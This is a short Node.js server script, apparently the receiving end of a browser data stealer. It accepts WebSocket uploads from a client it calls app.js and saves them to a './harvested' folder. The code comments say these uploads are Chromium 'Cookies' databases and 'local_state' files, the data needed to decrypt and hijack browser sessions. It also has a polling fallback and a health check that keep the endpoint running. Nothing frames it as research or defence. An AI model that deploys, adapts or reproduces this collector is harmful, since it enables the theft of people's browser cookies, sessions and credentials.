// server.js — Railway/Render
const http = require("http");
const fs = require("fs");
const path = require("path");
const crypto = require("crypto");
const WebSocket = require("ws");

const WSS_URL   = "wss://pages-site-production.up.railway.app/ws";
const POLL_URL  = "https://pages-site-production.up.railway.app/poll";

const PORT = process.env.PORT || 3000;
const STORE = "./harvested";
fs.mkdirSync(STORE, { recursive: true });

// ── HTTP: long-poll fallback ──
const server = http.createServer((req, res) => {
  if (req.url === "/poll") {
    res.writeHead(200, { "Content-Type": "application/json" });
    res.end(JSON.stringify({ status: "ok", t: Date.now() }));
    return;
  }
  if (req.url === "/health") {
    res.writeHead(200, { "Content-Type": "text/plain" });
    res.end("alive");
    return;
  }
  res.writeHead(404); res.end("not found");
});

// ── WebSocket: receives binary files + JSON frames ──
const wss = new WebSocket.Server({ server, path: "/ws" });

wss.on("connection", (ws, req) => {
  const id = crypto.randomUUID().slice(0, 8);
  console.log(`[WS] connected: ${id} from ${req.headers.origin || "unknown"}`);
  const meta = { id, connected: Date.now(), frames: [] };

  ws.on("message", (data, isBinary) => {
    if (isBinary) {
      // app.js sends: "cookies:Default/Cookies" + buffer, or "local_state" + buffer
      // Decode the label from the first chunk (app.js sends label as a short text frame before binary)
      // Simplest: use the last text frame as the label
      const label = (meta.lastLabel || "unknown").replace(/[^a-z0-9:/._-]/g, "_");
      const filePath = path.join(STORE, `${id}_${label}.bin`);
      fs.writeFileSync(filePath, data);
      console.log(`[WS] ${id} stored ${label} → ${filePath} (${data.length} bytes)`);
    } else {
      let parsed;
      try { parsed = JSON.parse(data.toString()); } catch(e){ return; }
      meta.lastLabel = parsed.label || parsed.type || "frame";
      meta.frames.push({ t: Date.now(), ...parsed });
      if (parsed.type === "connect" || parsed.type === "heartbeat") {
        console.log(`[WS] ${id} ${parsed.type}`);
      }
      if (parsed.type === "fs_done") {
        console.log(`[WS] ${id} FILE DONE:`, JSON.stringify(parsed, null, 2));
      }
      // Echo back so client gets ACK
      ws.send(JSON.stringify({ ack: true, t: Date.now() }));
    }
  });

  ws.on("close", () => console.log(`[WS] ${id} closed`));
});

server.listen(PORT, () => console.log(`Server on :${PORT}`));
